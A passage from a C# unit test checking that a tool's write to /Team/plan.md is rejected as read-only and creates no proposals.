        var result = await alice.ToolAsync("write", Args(("path", "/Team/plan.md"), ("content", "x\n"), ("version", version)), key);

        Assert.True(result.IsError, Text(result));
        Assert.Contains("read-only", Text(result), StringComparison.Ordinal);
        Assert.Empty((await ProposalsAsync(alice))["proposals"]!.AsArray());
    }
}
